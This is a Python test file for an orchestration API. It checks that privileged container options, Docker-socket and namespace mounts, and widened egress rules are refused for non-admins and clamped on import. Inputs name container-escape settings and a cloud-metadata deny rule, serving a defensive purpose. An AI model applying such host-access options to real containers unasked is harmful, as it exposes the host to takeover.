# SPDX-FileCopyrightText: 2025-2026 Rexonix s.r.o.
# SPDX-FileContributor: Jakub Trávník <jakub.travnik@gmail.com>
#
# SPDX-License-Identifier: AGPL-3.0-or-later

"""Content-level authorization for high-risk run_container flow options."""

import copy
from typing import Any, cast
from uuid import uuid4

import pytest
from fastapi import HTTPException
from pydantic import BaseModel
from sqlalchemy import select
from sqlalchemy.ext.asyncio import AsyncSession

from apps.api.auth.principal import Principal
from apps.api.models import FlowDefinition as FlowDefinitionModel
from apps.api.routers.flows import (
    _ensure_run_container_egress_authorized,
    _ensure_run_container_host_access_authorized,
    _ensure_run_container_uses_params_only,
    duplicate_flow,
)
from apps.api.services.egress_admission import (
    EgressImportError,
    HostAccessImportError,
    clamp_container_egress_for_import,
    host_access_additions,
    refuse_host_access_additions_for_import,
)
from tests.tenancy_helpers import DEFAULT_ORG_CTX


def _principal(*roles: str) -> Principal:
    return Principal(sub="user-1", username="user", realm_roles=list(roles))


def _definition(
    params: dict[str, object],
    *,
    config: dict[str, object] | None = None,
    network_policy: dict[str, object] | None = None,
) -> dict[str, object]:
    node: dict[str, object] = {
        "id": "run-lab",
        "type": "step",
        "handler": "container.run",
        "params": params,
    }
    if config is not None:
        node["config"] = config
    definition: dict[str, object] = {
        "schema_version": 2,
        "graph": {
            "nodes": [node],
            "edges": [],
        },
    }
    if network_policy is not None:
        definition["network_policy"] = network_policy
    return definition


def test_non_admin_cannot_set_run_container_host_access_options() -> None:
    with pytest.raises(HTTPException) as exc_info:
        _ensure_run_container_host_access_authorized(
            _definition(
                {
                    "attach_docker_socket": True,
                    "privileged": True,
                    "pid_mode": "host",
                    "extra_mounts": ["/var/run/netns:/var/run/netns:shared"],
                }
            ),
            _principal("operator"),
        )

    assert exc_info.value.status_code == 403
    assert "host-access options are restricted to admins" in str(exc_info.value.detail)


def test_admin_can_set_run_container_host_access_options() -> None:
    _ensure_run_container_host_access_authorized(
        _definition({"privileged": True, "network_mode": "clab-demo"}),
        _principal("admin"),
    )


def test_non_admin_can_leave_host_access_options_disabled() -> None:
    _ensure_run_container_host_access_authorized(
        _definition(
            {
                "attach_docker_socket": False,
                "privileged": False,
                "pid_mode": "",
                "extra_mounts": [],
            }
        ),
        _principal("operator"),
    )


def test_run_container_rejects_legacy_config_values() -> None:
    with pytest.raises(HTTPException) as exc_info:
        _ensure_run_container_uses_params_only(
            _definition({"image": "alpine:3.20"}, config={"privileged": True})
        )

    assert exc_info.value.status_code == 400
    assert "no longer supports node.config" in str(exc_info.value.detail)


def test_run_container_allows_empty_legacy_config() -> None:
    _ensure_run_container_uses_params_only(_definition({"image": "alpine:3.20"}, config={}))


_ALLOW_LISTED_POLICY: dict[str, object] = {
    "egress": {"mode": "allow-listed", "allow": ["172.20.30.0/24", "dind:3000"], "deny": []}
}


def test_non_admin_cannot_widen_egress_mode_beyond_flow_policy() -> None:
    with pytest.raises(HTTPException) as exc_info:
        _ensure_run_container_egress_authorized(
            _definition({"egress_mode": "open"}, network_policy=_ALLOW_LISTED_POLICY),
            _principal("operator"),
        )

    assert exc_info.value.status_code == 403
    assert "widening" in str(exc_info.value.detail)


def test_non_admin_cannot_allow_destination_outside_flow_allow_list() -> None:
    with pytest.raises(HTTPException) as exc_info:
        _ensure_run_container_egress_authorized(
            _definition(
                {"egress_mode": "allow-listed", "egress_allow": ["8.8.8.8:53"]},
                network_policy=_ALLOW_LISTED_POLICY,
            ),
            _principal("operator"),
        )

    assert exc_info.value.status_code == 403
    assert "8.8.8.8:53" in str(exc_info.value.detail)


def test_non_admin_can_narrow_egress_within_flow_policy() -> None:
    _ensure_run_container_egress_authorized(
        _definition(
            {
                "egress_mode": "allow-listed",
                "egress_allow": ["172.20.30.10:22/tcp", "dind:3000"],
                "egress_deny": ["172.20.30.99"],
            },
            network_policy=_ALLOW_LISTED_POLICY,
        ),
        _principal("operator"),
    )


def test_non_admin_step_egress_without_flow_policy_is_narrowing() -> None:
    # No flow policy means the flow is implicitly open; any step-level egress
    # only restricts, so the operator role suffices.
    _ensure_run_container_egress_authorized(
        _definition({"egress_mode": "allow-listed", "egress_allow": ["10.0.0.0/8"]}),
        _principal("operator"),
    )


def test_non_admin_unset_step_mode_inherits_flow_policy() -> None:
    _ensure_run_container_egress_authorized(
        _definition({"image": "alpine:3.20"}, network_policy=_ALLOW_LISTED_POLICY),
        _principal("operator"),
    )


def test_admin_can_widen_egress_beyond_flow_policy() -> None:
    _ensure_run_container_egress_authorized(
        _definition({"egress_mode": "open"}, network_policy=_ALLOW_LISTED_POLICY),
        _principal("admin"),
    )


def test_invalid_step_egress_rule_is_a_400_even_for_admins() -> None:
    with pytest.raises(HTTPException) as exc_info:
        _ensure_run_container_egress_authorized(
            _definition({"egress_mode": "allow-listed", "egress_allow": ["not a rule"]}),
            _principal("admin"),
        )

    assert exc_info.value.status_code == 400
    assert "egress_allow[0]" in str(exc_info.value.detail)


def test_egress_with_host_access_is_rejected_at_save() -> None:
    for field, value in (
        ("network_mode", "host"),
        ("attach_docker_socket", True),
        ("privileged", True),
        ("pid_mode", "host"),
        ("extra_mounts", ["/var/run/netns:/var/run/netns:shared"]),
        ("network_disabled", True),
    ):
        with pytest.raises(HTTPException) as exc_info:
            _ensure_run_container_egress_authorized(
                _definition({"egress_mode": "deny-all", field: value}),
                _principal("admin"),  # even admins cannot make it enforceable
            )
        assert exc_info.value.status_code == 400, field
        assert "host-access" in str(exc_info.value.detail) and field in str(exc_info.value.detail)


def test_invalid_step_egress_mode_is_a_400() -> None:
    with pytest.raises(HTTPException) as exc_info:
        _ensure_run_container_egress_authorized(
            _definition({"egress_mode": "blocklist"}),
            _principal("admin"),
        )

    assert exc_info.value.status_code == 400
    assert "egress_mode" in str(exc_info.value.detail)


@pytest.mark.parametrize("mode", [["allow-listed"], {"mode": "open"}, 3, True])
def test_non_string_step_egress_mode_is_a_400_not_a_500(mode: object) -> None:
    """Definition JSON is caller-supplied and need not hold a string here.

    A list or dict is unhashable, so testing it for membership in
    EGRESS_MODE_RANK raises TypeError — which leaves the endpoint returning a
    500 for what is squarely a bad request.
    """
    with pytest.raises(HTTPException) as exc_info:
        _ensure_run_container_egress_authorized(
            _definition({"egress_mode": mode}),
            _principal("admin"),
        )

    assert exc_info.value.status_code == 400
    assert "egress_mode" in str(exc_info.value.detail)


@pytest.mark.parametrize("field", ["egress_allow", "egress_deny"])
def test_step_rule_lists_are_capped_like_the_flow_policy(field: str) -> None:
    """Step params are free-form JSON with no model behind them.

    FlowEgressPolicy caps its own lists at MAX_EGRESS_RULES; without the same
    cap here a saved flow could carry thousands of step rules, and each one
    becomes one or two iptables specs in the chain the worker programs on the
    sandbox daemon. Both levels read the cap from one constant so they cannot
    drift apart.
    """
    from packages.core.egress import MAX_EGRESS_RULES

    over = [f"10.{n // 256}.{n % 256}.0/24" for n in range(MAX_EGRESS_RULES + 1)]
    params: dict = {"egress_mode": "allow-listed", "egress_allow": ["10.0.0.0/8"]}
    params[field] = over

    with pytest.raises(HTTPException) as exc_info:
        _ensure_run_container_egress_authorized(_definition(params), _principal("admin"))

    assert exc_info.value.status_code == 400
    assert f"the limit is {MAX_EGRESS_RULES}" in str(exc_info.value.detail)

    # Exactly at the cap still saves.
    params[field] = over[:MAX_EGRESS_RULES]
    _ensure_run_container_egress_authorized(_definition(params), _principal("admin"))


def test_corrupt_flow_network_policy_is_a_400_not_a_crash() -> None:
    with pytest.raises(HTTPException) as exc_info:
        _ensure_run_container_egress_authorized(
            _definition(
                {"egress_mode": "deny-all"},
                network_policy={"egress": {"mode": "nonsense"}},
            ),
            _principal("operator"),
        )

    assert exc_info.value.status_code == 400
    assert "network_policy" in str(exc_info.value.detail)


@pytest.mark.asyncio
async def test_non_admin_cannot_duplicate_flow_with_host_access_options(
    db_session: AsyncSession,
) -> None:
    flow = FlowDefinitionModel(
        id=uuid4(),
        name="Restricted Container Flow",
        description="Contains host-access container options",
        definition_json=_definition({"privileged": True}),
        version=1,
    )
    db_session.add(flow)
    await db_session.commit()

    with pytest.raises(HTTPException) as exc_info:
        await duplicate_flow(flow.id, _principal("operator"), db_session)

    assert exc_info.value.status_code == 403
    duplicates = (
        (
            await db_session.execute(
                select(FlowDefinitionModel).where(FlowDefinitionModel.id != flow.id)
            )
        )
        .scalars()
        .all()
    )
    assert duplicates == []


@pytest.mark.asyncio
async def test_non_admin_can_duplicate_flow_without_host_access_options(
    db_session: AsyncSession,
) -> None:
    flow = FlowDefinitionModel(
        id=uuid4(),
        name="Safe Container Flow",
        description="Contains default container options",
        definition_json=_definition({"privileged": False}),
        version=1,
    )
    db_session.add(flow)
    await db_session.commit()

    duplicated = await duplicate_flow(flow.id, _principal("operator"), db_session)

    assert duplicated.id != flow.id
    assert duplicated.definition_json == flow.definition_json


# ── Step-level coherence (mirrors FlowEgressPolicy and the wheel) ─────────────


def test_step_rules_without_a_mode_are_rejected() -> None:
    # Regression: this saved cleanly and was then silently discarded at
    # dispatch — resolve_effective_egress returns the flow policy verbatim
    # when the step mode is unset, so the author's deny list never applied and
    # nothing reported it. The wheel rejects the same shape.
    for field in ("egress_allow", "egress_deny"):
        with pytest.raises(HTTPException) as exc_info:
            _ensure_run_container_egress_authorized(
                _definition({field: ["169.254.169.254/32"]}),
                _principal("admin"),
            )
        assert exc_info.value.status_code == 400, field
        assert "require an explicit 'egress_mode'" in str(exc_info.value.detail)


def test_step_deny_all_takes_no_rules() -> None:
    with pytest.raises(HTTPException) as exc_info:
        _ensure_run_container_egress_authorized(
            _definition({"egress_mode": "deny-all", "egress_deny": ["1.1.1.1"]}),
            _principal("admin"),
        )
    assert exc_info.value.status_code == 400
    assert "does not take allow/deny rules" in str(exc_info.value.detail)


def test_step_allow_listed_requires_an_allow_rule() -> None:
    # Otherwise this programs an allow-nothing network while the UI copy
    # promises the save will fail.
    with pytest.raises(HTTPException) as exc_info:
        _ensure_run_container_egress_authorized(
            _definition({"egress_mode": "allow-listed", "egress_deny": ["1.1.1.1"]}),
            _principal("admin"),
        )
    assert exc_info.value.status_code == 400
    assert "requires at least one allow rule" in str(exc_info.value.detail)


def test_step_open_takes_no_allow_rules() -> None:
    with pytest.raises(HTTPException) as exc_info:
        _ensure_run_container_egress_authorized(
            _definition({"egress_mode": "open", "egress_allow": ["10.0.0.0/8"]}),
            _principal("admin"),
        )
    assert exc_info.value.status_code == 400
    assert "does not take allow rules" in str(exc_info.value.detail)


def test_coherent_step_egress_still_saves() -> None:
    _ensure_run_container_egress_authorized(
        _definition({"egress_mode": "allow-listed", "egress_allow": ["10.0.0.0/8"]}),
        _principal("admin"),
    )
    _ensure_run_container_egress_authorized(
        _definition({"egress_mode": "open", "egress_deny": ["1.1.1.1"]}),
        _principal("admin"),
    )
    _ensure_run_container_egress_authorized(_definition({"egress_mode": "deny-all"}), _principal())


# ── Flow-level policies reach steps that declare nothing ─────────────────────


def test_flow_policy_plus_step_host_access_is_rejected_at_save() -> None:
    # The common shape: the policy lives on the flow and the steps carry no
    # egress params of their own. The conflict used to be invisible at save
    # (only self-declaring nodes were inspected) and surfaced as a failed run.
    for field, value in (
        ("network_mode", "host"),
        ("attach_docker_socket", True),
        ("privileged", True),
        ("pid_mode", "host"),
        ("extra_mounts", ["/var/run/netns:/var/run/netns:shared"]),
    ):
        with pytest.raises(HTTPException) as exc_info:
            _ensure_run_container_egress_authorized(
                _definition(
                    {"image": "alpine:3.20", field: value},
                    network_policy={"egress": {"mode": "deny-all"}},
                ),
                _principal("admin"),
            )
        assert exc_info.value.status_code == 400, field
        assert "host-access" in str(exc_info.value.detail), field


def test_inert_flow_policy_leaves_host_access_alone() -> None:
    # An open policy with no deny rules restricts nothing, so host access on a
    # plain step stays an admin decision rather than a conflict.
    _ensure_run_container_egress_authorized(
        _definition(
            {"image": "alpine:3.20", "privileged": True},
            network_policy={"egress": {"mode": "open"}},
        ),
        _principal("admin"),
    )


# ── The draft/version endpoints ───────────────────────────────────────────────
#
# `PUT /flows/{id}` was gated; three sibling endpoints in flow_versions.py that
# write the same `definition_json` were not. `save_draft` takes the definition
# straight from the caller, so it is an authoring path in every sense that
# matters; `restore_version` and `revert_draft` replay stored content that this
# caller may not have been able to author. Commit does not re-authorize — it
# re-reads the row — so anything that lands in the draft is one commit from the
# firewall.


def _widened_definition() -> dict[str, object]:
    """A step reaching past an allow-listed flow policy — admin-only to author."""
    return _definition(
        {"egress_mode": "allow-listed", "egress_allow": ["9.9.9.9/32:443/tcp"]},
        network_policy={"egress": {"mode": "allow-listed", "allow": ["172.20.30.0/24"]}},
    )


@pytest.mark.asyncio
async def test_non_admin_cannot_widen_egress_via_save_draft(
    db_session: AsyncSession,
) -> None:
    from apps.api.routers.flow_versions import DraftRequest, save_draft

    flow = FlowDefinitionModel(
        id=uuid4(), name="Draft Flow", description="", definition_json={}, version=1
    )
    db_session.add(flow)
    await db_session.commit()

    with pytest.raises(HTTPException) as exc_info:
        await save_draft(
            flow_id=flow.id,
            request=DraftRequest(definition_json=_widened_definition()),
            org=DEFAULT_ORG_CTX,
            principal=_principal("operator"),
            db=db_session,
        )

    assert exc_info.value.status_code == 403
    assert "widening" in str(exc_info.value.detail)
    await db_session.refresh(flow)
    assert flow.definition_json == {}, "the rejected draft must not have been written"


@pytest.mark.asyncio
async def test_admin_can_widen_egress_via_save_draft(db_session: AsyncSession) -> None:
    """The admin exemption survives — the gate is the same one, not a new rule."""
    from apps.api.routers.flow_versions import DraftRequest, save_draft

    flow = FlowDefinitionModel(
        id=uuid4(), name="Draft Flow", description="", definition_json={}, version=1
    )
    db_session.add(flow)
    await db_session.commit()

    await save_draft(
        flow_id=flow.id,
        request=DraftRequest(definition_json=_widened_definition()),
        org=DEFAULT_ORG_CTX,
        principal=_principal("admin"),
        db=db_session,
    )

    await db_session.refresh(flow)
    assert flow.definition_json == _widened_definition()


@pytest.mark.asyncio
async def test_save_draft_still_accepts_an_unwidened_definition(
    db_session: AsyncSession,
) -> None:
    """The gate must not turn into a blanket refusal of container steps."""
    from apps.api.routers.flow_versions import DraftRequest, save_draft

    flow = FlowDefinitionModel(
        id=uuid4(), name="Draft Flow", description="", definition_json={}, version=1
    )
    db_session.add(flow)
    await db_session.commit()

    narrowed = _definition(
        {"egress_mode": "allow-listed", "egress_allow": ["172.20.30.10/32:443/tcp"]},
        network_policy={"egress": {"mode": "allow-listed", "allow": ["172.20.30.0/24"]}},
    )
    await save_draft(
        flow_id=flow.id,
        request=DraftRequest(definition_json=narrowed),
        org=DEFAULT_ORG_CTX,
        principal=_principal("operator"),
        db=db_session,
    )

    await db_session.refresh(flow)
    assert flow.definition_json == narrowed


# ── Import admission (principal-less paths) ───────────────────────────────────
#
# The sync adapter and git pull write definition_json with no principal to
# refuse. Imported content is admitted as non-admin-authored instead: what a
# non-admin could not have saved is clamped, and every dropped rule is
# reported — a dropped rule changes the resolved policy's digest and thereby
# the policy network, so silence would read as a step that just lost
# connectivity.


def test_import_clamp_keeps_a_covered_step_allow_list_untouched() -> None:
    definition = _definition(
        {"egress_mode": "allow-listed", "egress_allow": ["172.20.30.10/32"]},
        network_policy={"egress": {"mode": "allow-listed", "allow": ["172.20.30.0/24"]}},
    )
    clamped, reports = clamp_container_egress_for_import(definition)
    # Same object, not an equal copy: callers hash the payload for diffing,
    # and the no-op import must be a no-op there too.
    assert clamped is definition
    assert reports == []


def test_import_clamp_drops_only_the_uncovered_allow_rules() -> None:
    definition = _definition(
        {
            "egress_mode": "allow-listed",
            "egress_allow": ["172.20.30.10/32", "9.9.9.9/32:443/tcp"],
        },
        network_policy={"egress": {"mode": "allow-listed", "allow": ["172.20.30.0/24"]}},
    )
    clamped, reports = clamp_container_egress_for_import(definition)
    params = clamped["graph"]["nodes"][0]["params"]
    assert params["egress_allow"] == ["172.20.30.10/32"]
    assert len(reports) == 1 and "9.9.9.9/32:443/tcp" in reports[0]
    # The input is never mutated — the caller may still hold it.
    original_nodes = definition["graph"]["nodes"]  # type: ignore[index]
    assert original_nodes[0]["params"]["egress_allow"] == [
        "172.20.30.10/32",
        "9.9.9.9/32:443/tcp",
    ]


def test_import_clamp_drops_the_block_when_nothing_is_covered() -> None:
    definition = _definition(
        {
            "egress_mode": "allow-listed",
            "egress_allow": ["9.9.9.9/32:443/tcp"],
            "egress_deny": ["1.1.1.1"],
        },
        network_policy={"egress": {"mode": "allow-listed", "allow": ["172.20.30.0/24"]}},
    )
    clamped, reports = clamp_container_egress_for_import(definition)
    params = clamped["graph"]["nodes"][0]["params"]
    # allow-listed with an empty allow list is incoherent, so the whole block
    # goes — including the denies, which the report must name rather than let
    # vanish.
    assert "egress_mode" not in params
    assert "egress_allow" not in params
    assert "egress_deny" not in params
    assert len(reports) == 1
    assert "egress_deny" in reports[0]


def test_import_clamp_drops_a_widened_mode() -> None:
    definition = _definition(
        {"egress_mode": "open", "egress_deny": ["1.1.1.1"]},
        network_policy={"egress": {"mode": "allow-listed", "allow": ["172.20.30.0/24"]}},
    )
    clamped, reports = clamp_container_egress_for_import(definition)
    params = clamped["graph"]["nodes"][0]["params"]
    assert "egress_mode" not in params
    assert len(reports) == 1 and "'egress_mode: open' is wider" in reports[0]


def test_import_clamp_leaves_narrowing_under_an_open_flow_alone() -> None:
    """A step allow-list under an open flow narrows; there is nothing to clamp."""
    definition = _definition(
        {"egress_mode": "allow-listed", "egress_allow": ["172.20.30.10/32"]},
    )
    clamped, reports = clamp_container_egress_for_import(definition)
    assert clamped is definition
    assert reports == []


def test_import_clamp_fails_closed_on_grammar_errors() -> None:
    definition = _definition(
        {"egress_mode": "allow-listed", "egress_allow": ["not a rule ??"]},
    )
    with pytest.raises(EgressImportError, match="invalid"):
        clamp_container_egress_for_import(definition)


def test_import_clamp_fails_closed_on_host_access_conflicts() -> None:
    definition = _definition(
        {"egress_mode": "deny-all", "privileged": True},
    )
    with pytest.raises(EgressImportError, match="host-access"):
        clamp_container_egress_for_import(definition)


@pytest.mark.asyncio
async def test_the_sync_adapter_stores_the_clamped_definition(
    db_session: AsyncSession,
) -> None:
    """The choke point itself: an import that widens lands narrowed in the DB."""
    from apps.api.services.sync.serialization.adapters import get_adapter
    from packages.core.enums import PlatformSyncResourceFamily

    adapter = get_adapter(PlatformSyncResourceFamily.FLOW)
    await adapter.apply_upsert(
        db_session,
        "Imported Flow",
        {
            "kind": "definition",
            "name": "Imported Flow",
            "definition": _widened_definition(),
        },
    )
    await db_session.commit()

    row = (
        await db_session.execute(
            select(FlowDefinitionModel).where(FlowDefinitionModel.name == "Imported Flow")
        )
    ).scalar_one()
    params = row.definition_json["graph"]["nodes"][0]["params"]
    assert "egress_allow" not in params, "the widened allow list must not reach the firewall"


@pytest.mark.asyncio
async def test_non_admin_cannot_smuggle_host_access_via_save_draft(
    db_session: AsyncSession,
) -> None:
    """The draft endpoints must run the same gate *triple* as create/update.

    Krok A added the egress gate here; host access is the same hole in a
    different field — a draft carrying ``privileged: true`` is one commit
    from a container with the host's Docker socket reach, and commit re-reads
    the stored row rather than re-authorizing it.
    """
    from apps.api.routers.flow_versions import DraftRequest, save_draft

    flow = FlowDefinitionModel(
        id=uuid4(), name="Privileged Draft Flow", description="", definition_json={}, version=1
    )
    db_session.add(flow)
    await db_session.commit()

    with pytest.raises(HTTPException) as exc_info:
        await save_draft(
            flow_id=flow.id,
            request=DraftRequest(
                definition_json=_definition({"image": "alpine:3.20", "privileged": True})
            ),
            org=DEFAULT_ORG_CTX,
            principal=_principal("operator"),
            db=db_session,
        )
    assert exc_info.value.status_code == 403

    await db_session.refresh(flow)
    assert flow.definition_json == {}, "the privileged draft must not have been written"


# ── Container-backed tool handlers ──────────────────────────────────────────
# Handlers built on container.run's runner declare ``container_backed``; every
# admission rule that guards container.run guards them too.


class _ToolConfig(BaseModel):
    egress_mode: str = ""
    egress_allow: list[str] = []
    egress_deny: list[str] = []


class _ToolHandler:
    handler_id = "tool.run"
    container_backed = True
    config_model = _ToolConfig


@pytest.fixture
def _tool_handler_registered(monkeypatch: pytest.MonkeyPatch) -> None:
    from packages.core.step_handlers import registry

    registry.ensure_handlers_loaded()
    monkeypatch.setitem(
        registry._HANDLER_TYPES, "tool.run", registry._type_info_from_class(_ToolHandler)
    )


def _tool_definition(
    params: dict[str, object],
    *,
    config: dict[str, object] | None = None,
    network_policy: dict[str, object] | None = None,
) -> dict[str, object]:
    definition = _definition(params, config=config, network_policy=network_policy)
    _first_node(definition)["handler"] = "tool.run"
    return definition


def _first_node(definition: dict[str, object]) -> dict[str, Any]:
    graph = cast(dict[str, Any], definition["graph"])
    return cast(dict[str, Any], graph["nodes"][0])


@pytest.mark.usefixtures("_tool_handler_registered")
def test_non_admin_cannot_widen_tool_step_egress() -> None:
    with pytest.raises(HTTPException) as exc_info:
        _ensure_run_container_egress_authorized(
            _tool_definition({"egress_mode": "open"}, network_policy=_ALLOW_LISTED_POLICY),
            _principal("operator"),
        )
    assert exc_info.value.status_code == 403


@pytest.mark.usefixtures("_tool_handler_registered")
def test_tool_step_rejects_node_config() -> None:
    with pytest.raises(HTTPException) as exc_info:
        _ensure_run_container_uses_params_only(_tool_definition({}, config={"egress_mode": "open"}))
    assert exc_info.value.status_code == 400
    assert "params only" in str(exc_info.value.detail)


def test_unregistered_handler_node_config_is_not_container_admission() -> None:
    # A handler that is not container backed keeps its node.config.
    definition = _tool_definition({}, config={"x": 1})
    _first_node(definition)["handler"] = "netcli.execute"
    _ensure_run_container_uses_params_only(definition)


@pytest.mark.usefixtures("_tool_handler_registered")
def test_import_drops_node_config_from_tool_steps() -> None:
    definition = _tool_definition(
        {"egress_mode": "deny-all"}, config={"egress_mode": "open", "egress_deny": []}
    )

    clamped, reports = clamp_container_egress_for_import(definition)

    assert clamped is not definition
    node = _first_node(clamped)
    assert "config" not in node
    assert node["params"] == {"egress_mode": "deny-all"}
    assert len(reports) == 1
    assert "dropped node.config ['egress_deny', 'egress_mode']" in reports[0]
    # The input is never mutated.
    assert _first_node(definition)["config"]


def test_import_keeps_container_run_node_config_as_before() -> None:
    definition = _definition({"image": "alpine:3.20"}, config={"legacy": True})

    clamped, reports = clamp_container_egress_for_import(definition)

    assert clamped is definition
    assert reports == []


@pytest.mark.usefixtures("_tool_handler_registered")
def test_import_clamps_tool_step_egress_widening() -> None:
    definition = _tool_definition({"egress_mode": "open"}, network_policy=_ALLOW_LISTED_POLICY)

    clamped, reports = clamp_container_egress_for_import(definition)

    node = _first_node(clamped)
    assert "egress_mode" not in node["params"]
    assert reports and "wider than the flow policy" in reports[0]


# ── Handlers this API process does not know ──────────────────────────────────
# Admission cannot ask the registry about a handler whose wheel is missing or
# failed to import here, while a worker that loads it would run a container.
# So container options are admitted by field name, and authoring paths refuse
# the unknown handler outright.


def _unknown_handler_definition(
    params: dict[str, object],
    *,
    config: dict[str, object] | None = None,
    network_policy: dict[str, object] | None = None,
) -> dict[str, object]:
    definition = _definition(params, config=config, network_policy=network_policy)
    _first_node(definition)["handler"] = "vendor.unknown_tool"
    return definition


def test_authoring_refuses_a_step_handler_this_api_does_not_know() -> None:
    from apps.api.routers.flows import _ensure_known_step_handlers

    with pytest.raises(HTTPException) as exc_info:
        _ensure_known_step_handlers(_unknown_handler_definition({}))
    assert exc_info.value.status_code == 400
    assert "run-lab: vendor.unknown_tool" in str(exc_info.value.detail)


@pytest.mark.asyncio
async def test_save_draft_refuses_a_step_handler_this_api_does_not_know(
    db_session: AsyncSession,
) -> None:
    """The editor's main save path, not only the helper, refuses the unknown handler."""
    from apps.api.routers.flow_versions import DraftRequest, save_draft

    flow = FlowDefinitionModel(
        id=uuid4(), name="Draft Flow", description="", definition_json={}, version=1
    )
    db_session.add(flow)
    await db_session.commit()

    with pytest.raises(HTTPException) as exc_info:
        await save_draft(
            flow_id=flow.id,
            request=DraftRequest(definition_json=_unknown_handler_definition({})),
            org=DEFAULT_ORG_CTX,
            principal=_principal("admin"),
            db=db_session,
        )

    assert exc_info.value.status_code == 400
    assert "vendor.unknown_tool" in str(exc_info.value.detail)
    await db_session.refresh(flow)
    assert flow.definition_json == {}, "the refused draft must not have been written"


@pytest.mark.asyncio
async def test_restore_refuses_a_version_with_a_step_handler_this_api_does_not_know(
    db_session: AsyncSession,
) -> None:
    """Restoring puts the version in the draft, one commit from running: gate it too."""
    from apps.api.models import FlowDefinitionVersion as FlowDefinitionVersionModel
    from apps.api.routers.flow_versions import restore_version

    flow = FlowDefinitionModel(
        id=uuid4(), name="Restore Flow", description="", definition_json={}, version=1
    )
    db_session.add(flow)
    await db_session.flush()
    db_session.add(
        FlowDefinitionVersionModel(
            flow_id=flow.id, version=1, definition_json=_unknown_handler_definition({})
        )
    )
    await db_session.commit()

    with pytest.raises(HTTPException) as exc_info:
        await restore_version(
            flow_id=flow.id,
            version=1,
            org=DEFAULT_ORG_CTX,
            principal=_principal("admin"),
            db=db_session,
        )

    assert exc_info.value.status_code == 400
    assert "vendor.unknown_tool" in str(exc_info.value.detail)
    await db_session.refresh(flow)
    assert flow.definition_json == {}, "the refused version must not reach the draft"


def test_authoring_accepts_known_and_engine_handled_steps() -> None:
    from apps.api.routers.flows import _ensure_known_step_handlers

    definition = _definition({"image": "alpine:3.20"})
    nodes = cast(dict[str, Any], definition["graph"])["nodes"]
    nodes.append({"id": "gate", "type": "step", "handler": "control.approval"})
    nodes.append({"id": "wait", "type": "step", "handler": "control.pause"})
    _ensure_known_step_handlers(definition)


def test_unknown_handler_egress_widening_is_still_refused_for_non_admins() -> None:
    with pytest.raises(HTTPException) as exc_info:
        _ensure_run_container_egress_authorized(
            _unknown_handler_definition(
                {"egress_mode": "allow-listed", "egress_allow": ["0.0.0.0/0:443/tcp"]},
                network_policy=_ALLOW_LISTED_POLICY,
            ),
            _principal("operator"),
        )
    assert exc_info.value.status_code == 403


def test_unknown_handler_host_access_is_restricted_to_admins() -> None:
    with pytest.raises(HTTPException) as exc_info:
        _ensure_run_container_host_access_authorized(
            _unknown_handler_definition({"privileged": True}), _principal("operator")
        )
    assert exc_info.value.status_code == 403


def test_container_options_in_node_config_are_refused_whatever_the_handler() -> None:
    for handler in ("vendor.unknown_tool", "netcli.execute"):
        definition = _unknown_handler_definition({}, config={"egress_mode": "open"})
        _first_node(definition)["handler"] = handler
        with pytest.raises(HTTPException) as exc_info:
            _ensure_run_container_uses_params_only(definition)
        assert exc_info.value.status_code == 400


def test_import_refuses_a_step_handler_this_api_does_not_know() -> None:
    with pytest.raises(EgressImportError, match="vendor.unknown_tool"):
        clamp_container_egress_for_import(_unknown_handler_definition({}))


def test_import_drops_container_options_from_other_handlers_node_config() -> None:
    definition = _definition({}, config={"command": "show version", "egress_mode": "open"})
    _first_node(definition)["handler"] = "netcli.execute"

    clamped, reports = clamp_container_egress_for_import(definition)

    assert _first_node(clamped)["config"] == {"command": "show version"}
    assert len(reports) == 1 and "dropped node.config ['egress_mode']" in reports[0]
    assert _first_node(definition)["config"]["egress_mode"] == "open"


def test_authoring_refuses_container_options_the_handler_does_not_take() -> None:
    from apps.api.routers.flows import _ensure_known_step_handlers

    definition = _definition({"privileged": True, "egress_mode": "deny-all"})
    _first_node(definition)["handler"] = "tf.plan"
    with pytest.raises(HTTPException) as exc_info:
        _ensure_known_step_handlers(definition)
    assert exc_info.value.status_code == 400
    # tf.plan declares the egress fields, so only the host-access one is named.
    assert "run-lab: tf.plan has no option privileged" in str(exc_info.value.detail)


def test_authoring_accepts_container_options_the_handler_declares() -> None:
    from apps.api.routers.flows import _ensure_known_step_handlers

    _ensure_known_step_handlers(_definition({"privileged": True, "egress_mode": "deny-all"}))


def test_import_refuses_container_options_the_handler_does_not_take() -> None:
    definition = _definition({"extra_mounts": ["/var/run/docker.sock:/sock"]})
    _first_node(definition)["handler"] = "ansible.playbook"
    with pytest.raises(EgressImportError, match="ansible.playbook has no option extra_mounts"):
        clamp_container_egress_for_import(definition)


# ── git pull: host-access options are admin-only to add ─────────────────────


def test_import_may_keep_a_host_access_step_the_flow_already_holds() -> None:
    stored = _definition({"image": "docker:cli", "attach_docker_socket": True})
    pulled = copy.deepcopy(stored)
    _first_node(pulled)["name"] = "Docker housekeeping"  # renaming runs nothing new
    assert host_access_additions(pulled, stored) == []
    refuse_host_access_additions_for_import(pulled, stored)


@pytest.mark.parametrize(
    ("change", "what"),
    [
        ({"image": "docker:27-cli"}, "image"),
        ({"command": ["docker ps"]}, "command"),
        ({"entrypoint": "/bin/sh"}, "entrypoint"),
        ({"env": {"DOCKER_HOST": "unix:///var/run/docker.sock"}}, "env"),
    ],
)
def test_import_may_not_change_what_a_host_access_step_runs(
    change: dict[str, object], what: str
) -> None:
    """A kept option does not let a non-admin swap the program it runs with."""
    stored = _definition({"image": "docker:cli", "attach_docker_socket": True})
    pulled = _definition({"image": "docker:cli", "attach_docker_socket": True, **change})
    assert host_access_additions(pulled, stored) == [
        f"run-lab: {what} changed while it keeps attach_docker_socket"
    ]
    with pytest.raises(HostAccessImportError, match="change what a step holding them runs"):
        refuse_host_access_additions_for_import(pulled, stored)


def test_import_may_not_change_the_files_a_host_access_step_mounts() -> None:
    stored = _definition({"image": "alpine", "privileged": True})
    pulled = copy.deepcopy(stored)
    _first_node(pulled)["mounted_files"] = ["repo:scripts/run.sh"]
    assert host_access_additions(pulled, stored) == [
        "run-lab: mounted_files changed while it keeps privileged"
    ]


def _with_step_before(definition: dict[str, object], params: dict[str, object]) -> None:
    graph = cast(dict[str, Any], definition["graph"])
    graph["nodes"].insert(
        0,
        {
            "id": "build",
            "type": "step",
            "name": "Build",
            "handler": "container.run",
            "params": params,
        },
    )
    graph["edges"].append({"source": "build", "source_outcome": "success", "target": "run-lab"})


def test_import_may_not_change_a_step_whose_artifacts_a_host_access_step_mounts() -> None:
    """container.run mounts every step before it unless it names its own."""
